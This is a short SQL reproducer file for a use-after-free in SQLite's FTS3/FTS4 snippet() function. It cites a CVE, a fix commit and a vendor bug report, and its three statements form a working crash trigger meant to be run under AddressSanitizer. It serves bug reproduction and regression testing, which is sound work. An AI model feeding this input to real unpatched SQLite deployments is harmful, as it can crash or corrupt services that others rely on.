-- CVE-2026-119372 (fix a87bd24, 2026-08-17, in upstream 3.54.0): FTS3/FTS4 snippet() UAF.
-- Vendor reproducer (sqlite.org/bugs/info/2026-08-17T09:18:24Z, Marc Heuse; simplified by drh).
-- Needs SQLITE_ENABLE_FTS3 + SQLITE_ENABLE_FTS3_PARENTHESIS + SQLITE_ENABLE_FTS4.
-- Run: ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 sqlite3_353_asan :memory: < uaf_inmemory.sql
CREATE VIRTUAL TABLE ft0 USING fts4;
INSERT INTO ft0 VALUES('0*bbb a');
SELECT snippet(ft0,'') FROM ft0 WHERE ft0 MATCH '"a" OR "" bbb NEAR 0 NEAR 1';
